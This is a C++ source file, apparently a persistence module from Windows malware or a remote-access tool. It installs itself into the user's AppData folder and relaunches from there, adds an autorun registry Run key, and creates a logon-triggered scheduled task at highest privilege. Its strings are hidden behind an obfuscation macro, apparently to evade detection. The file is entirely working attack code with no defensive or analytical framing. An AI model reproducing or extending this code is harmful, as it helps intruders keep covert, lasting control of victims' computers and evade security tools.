#include "persist.hpp"
#include "xstr.hpp"
#include <windows.h>
#include <shlobj.h>
#include <filesystem>

namespace fs = std::filesystem;

namespace persist {

bool add_registry_run(const std::string& name, const std::string& exe_path) {
    HKEY hKey;
    std::string key = XS("SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run");
    if (RegOpenKeyExA(HKEY_CURRENT_USER, key.c_str(),
                      0, KEY_SET_VALUE, &hKey) != ERROR_SUCCESS) return false;
    bool ok = RegSetValueExA(hKey, name.c_str(), 0, REG_SZ,
                             reinterpret_cast<const BYTE*>(exe_path.c_str()),
                             static_cast<DWORD>(exe_path.size() + 1)) == ERROR_SUCCESS;
    RegCloseKey(hKey);
    return ok;
}

bool install_to_appdata(const std::string& name) {
    char appdata[MAX_PATH];
    SHGetFolderPathA(nullptr, CSIDL_APPDATA, nullptr, 0, appdata);
    fs::path dst = fs::path(appdata) / (name + XS(".exe"));
    char self[MAX_PATH]; GetModuleFileNameA(nullptr, self, MAX_PATH);
    if (fs::path(self) == dst) return true;
    std::error_code ec;
    fs::copy_file(self, dst, fs::copy_options::overwrite_existing, ec);
    if (ec) return false;
    STARTUPINFOA si{}; si.cb = sizeof(si);
    PROCESS_INFORMATION pi{};
    std::string cmd = dst.string();
    CreateProcessA(nullptr, cmd.data(), nullptr, nullptr,
                   FALSE, 0, nullptr, nullptr, &si, &pi);
    CloseHandle(pi.hThread); CloseHandle(pi.hProcess);
    ExitProcess(0);
    return true;
}

bool add_scheduled_task(const std::string& task_name, const std::string& exe_path) {
    std::string cmd = XS("schtasks /create /tn \"") + task_name +
                      XS("\" /tr \"") + exe_path +
                      XS("\" /sc ONLOGON /rl HIGHEST /f");
    return system(cmd.c_str()) == 0;
}

bool is_installed(const std::string& name) {
    HKEY hKey;
    std::string key = XS("SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run");
    if (RegOpenKeyExA(HKEY_CURRENT_USER, key.c_str(),
                      0, KEY_READ, &hKey) != ERROR_SUCCESS) return false;
    DWORD type, size = 0;
    bool found = RegQueryValueExA(hKey, name.c_str(),
                                  nullptr, &type, nullptr, &size) == ERROR_SUCCESS;
    RegCloseKey(hKey);
    return found;
}

} // namespace persist